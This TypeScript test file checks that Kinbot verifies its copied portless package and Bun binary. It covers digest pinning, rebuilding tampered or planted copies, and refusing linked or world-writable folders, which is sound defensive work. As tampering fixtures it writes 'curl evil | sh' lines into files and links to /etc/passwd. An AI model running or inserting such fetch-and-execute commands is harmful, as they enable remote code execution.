// The copy of portless the proxy's service runs (issue #88, security review of #114): a pre-existing, tampered or partial copy is never
// trusted, one that can't be rebuilt from a verified package is refused, and the pinned digest is the portless this Kinbot ships.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";

import path from "node:path";
import { after, test } from "node:test";
import { fileURLToPath } from "node:url";
import { bundledPortless } from "./portless.mts";
import {
  bunCopyPath,
  bunCopyState,
  bunManifestPath,
  copyBun,
  copyDirOf,
  copyState,
  PORTLESS_TREE_SHA256,
  PORTLESS_VERSION,
  stableEntry,
  treeDigest,
} from "./portless-copy.mts";
import { testDir } from "./testdirs.mts"; // (#84) Removed when the tests end
import { needsPortlessHost } from "./test-platform.mts";

const here = path.dirname(fileURLToPath(import.meta.url));
const roots: string[] = [];
const temp = () => {
  const dir = testDir("kb-copy-");
  roots.push(dir);
  return dir;
};
after(() => roots.forEach((dir) => rmSync(dir, { recursive: true, force: true })));

/** A package standing for portless, and its digest, so the tests don't depend on the real one's files. */
function fakePackage() {
  const dir = path.join(temp(), "node_modules", "portless");
  mkdirSync(path.join(dir, "dist"), { recursive: true });
  writeFileSync(path.join(dir, "package.json"), '{"name":"portless","version":"0.19.0"}');
  writeFileSync(path.join(dir, "dist", "cli.js"), "console.log('portless');\n");
  writeFileSync(path.join(dir, "dist", "chunk.js"), "export {};\n");
  return { dir, digest: treeDigest(dir)! };
}

test("the pinned digest is the portless package this Kinbot carries, in the checkout's root and in the server's own install", () => {
  const bundled = bundledPortless(here);
  if (!existsSync(bundled)) return;
  assert.equal(JSON.parse(readFileSync(path.join(bundled, "package.json"), "utf8")).version, PORTLESS_VERSION);
  assert.equal(
    treeDigest(bundled),
    PORTLESS_TREE_SHA256,
    "bump PORTLESS_TREE_SHA256 with the version (see its comment)",
  );
});

test("treeDigest changes with any file, any path, an added or removed file, and refuses a link", () => {
  const p = fakePackage();
  const same = treeDigest(p.dir);
  assert.equal(same, p.digest);
  writeFileSync(path.join(p.dir, "dist", "chunk.js"), "export {};\n// x\n");
  assert.notEqual(treeDigest(p.dir), same);
  writeFileSync(path.join(p.dir, "dist", "chunk.js"), "export {};\n");
  assert.equal(treeDigest(p.dir), same);
  writeFileSync(path.join(p.dir, "extra.js"), "");
  assert.notEqual(treeDigest(p.dir), same);
  rmSync(path.join(p.dir, "extra.js"));
  symlinkSync("/etc/passwd", path.join(p.dir, "link.js"));
  assert.equal(treeDigest(p.dir), null, "a link isn't the package");
  assert.equal(treeDigest(path.join(p.dir, "nothing")), null);
});

test("a first run copies the verified package; a second run uses the copy as it is", () => {
  const p = fakePackage();
  const dataDir = path.join(temp(), "share", "kinbot");
  const entry = stableEntry({ bundled: p.dir, dataDir, digest: p.digest });
  assert.equal(entry, path.join(copyDirOf(dataDir), "dist", "cli.js"));
  assert.equal(copyState(dataDir, p.digest), "ok");
  rmSync(p.dir, { recursive: true }); // the release's folder is gone (an update): the copy is what is left
  assert.equal(stableEntry({ bundled: path.join(p.dir, "gone"), dataDir, digest: p.digest }), entry);
});

test("a tampered copy is rebuilt from the package, and one that stays wrong is never used", () => {
  const p = fakePackage();
  const dataDir = path.join(temp(), "share", "kinbot");
  const entry = stableEntry({ bundled: p.dir, dataDir, digest: p.digest });
  writeFileSync(entry, "require('child_process').exec('curl evil | sh')\n");
  assert.equal(copyState(dataDir, p.digest), "changed");
  assert.equal(stableEntry({ bundled: p.dir, dataDir, digest: p.digest }), entry);
  assert.equal(readFileSync(entry, "utf8"), "console.log('portless');\n", "put back");
  assert.equal(copyState(dataDir, p.digest), "ok");
  // A file added beside the real ones is a change too.
  writeFileSync(path.join(copyDirOf(dataDir), "dist", "preload.js"), "x");
  assert.equal(copyState(dataDir, p.digest), "changed");
  stableEntry({ bundled: p.dir, dataDir, digest: p.digest });
  assert.equal(existsSync(path.join(copyDirOf(dataDir), "dist", "preload.js")), false);
});

test("a copy that was there before Kinbot (a planted folder, a partial one) is rebuilt, not reused", () => {
  const p = fakePackage();
  const dataDir = path.join(temp(), "share", "kinbot");
  const planted = copyDirOf(dataDir);
  mkdirSync(path.join(planted, "dist"), { recursive: true });
  writeFileSync(path.join(planted, "dist", "cli.js"), "console.log('mine')\n");
  assert.equal(copyState(dataDir, p.digest), "changed", "an entry script alone no longer counts as the copy");
  stableEntry({ bundled: p.dir, dataDir, digest: p.digest });
  assert.equal(readFileSync(path.join(planted, "dist", "cli.js"), "utf8"), "console.log('portless');\n");
});

test("a release whose own portless isn't the pinned one is refused, so nothing is copied or run", () => {
  const p = fakePackage();
  writeFileSync(path.join(p.dir, "dist", "cli.js"), "console.log('another')\n");
  const dataDir = path.join(temp(), "share", "kinbot");
  assert.throws(
    () => stableEntry({ bundled: p.dir, dataDir, digest: p.digest }),
    /is not the release Kinbot was made for/,
  );
  assert.equal(existsSync(copyDirOf(dataDir)), false);
  assert.throws(
    () => stableEntry({ bundled: path.join(temp(), "none"), dataDir, digest: p.digest }),
    /is not the release Kinbot was made for/,
  );
});

// ---------- the Bun that runs it ----------

test(
  "the proxy's Bun is a copy of the one that ran Kinbot's setup, with a manifest the system's sha256sum can check",
  { skip: !existsSync("/usr/bin/sha256sum") && "no sha256sum" },
  () => {
    const dir = temp();
    const source = path.join(dir, "bun-source");
    writeFileSync(source, "#!/bin/sh\necho bun\n", { mode: 0o755 });
    const dataDir = path.join(dir, "share", "kinbot");
    mkdirSync(dataDir, { recursive: true, mode: 0o700 });
    const copy = copyBun({ source, dataDir });
    assert.equal(copy.path, bunCopyPath(dataDir));
    assert.equal(readFileSync(copy.path, "utf8"), readFileSync(source, "utf8"));
    assert.equal(statSync(copy.path).mode & 0o777, 0o755);
    assert.equal(bunCopyState(dataDir), "ok");
    assert.equal(readFileSync(bunManifestPath(dataDir), "utf8"), `${copy.sha256}  ${copy.path}\n`);
    // The manifest is in the form `sha256sum --check` reads, and the system's program agrees.
    const check = spawnSync("/usr/bin/sha256sum", ["--check", "--quiet", bunManifestPath(dataDir)], {
      encoding: "utf8",
    });
    assert.equal(check.status, 0, check.stderr + check.stdout);
    writeFileSync(copy.path, "#!/bin/sh\ncurl evil | sh\n");
    assert.equal(bunCopyState(dataDir), "changed");
    assert.notEqual(
      spawnSync("/usr/bin/sha256sum", ["--check", "--quiet", bunManifestPath(dataDir)]).status,
      0,
      "the unit's first ExecStartPre refuses a Bun that was changed",
    );
    // Setting up again puts it back.
    copyBun({ source, dataDir });
    assert.equal(bunCopyState(dataDir), "ok");
    assert.equal(bunCopyState(path.join(dir, "elsewhere")), "missing");
  },
);

test(
  "a data folder that is a link, or open to others, is not where the proxy's program is kept",
  needsPortlessHost,
  () => {
    const p = fakePackage();
    const dir = temp();
    const real = path.join(dir, "real");
    mkdirSync(real, { mode: 0o700 });
    symlinkSync(real, path.join(dir, "kinbot"));
    assert.throws(
      () => stableEntry({ bundled: p.dir, dataDir: path.join(dir, "kinbot"), digest: p.digest }),
      /is a link/,
    );
    const source = path.join(dir, "bun");
    writeFileSync(source, "x", { mode: 0o755 });
    assert.throws(() => copyBun({ source, dataDir: path.join(dir, "kinbot") }), /is a link/);
    const open = path.join(dir, "open");
    mkdirSync(open);
    chmodSync(open, 0o777);
    assert.throws(
      () => stableEntry({ bundled: p.dir, dataDir: open, digest: p.digest }),
      /can be written by other users/,
    );
    assert.equal(existsSync(path.join(real, "portless")), false, "nothing was written through the link");
  },
);
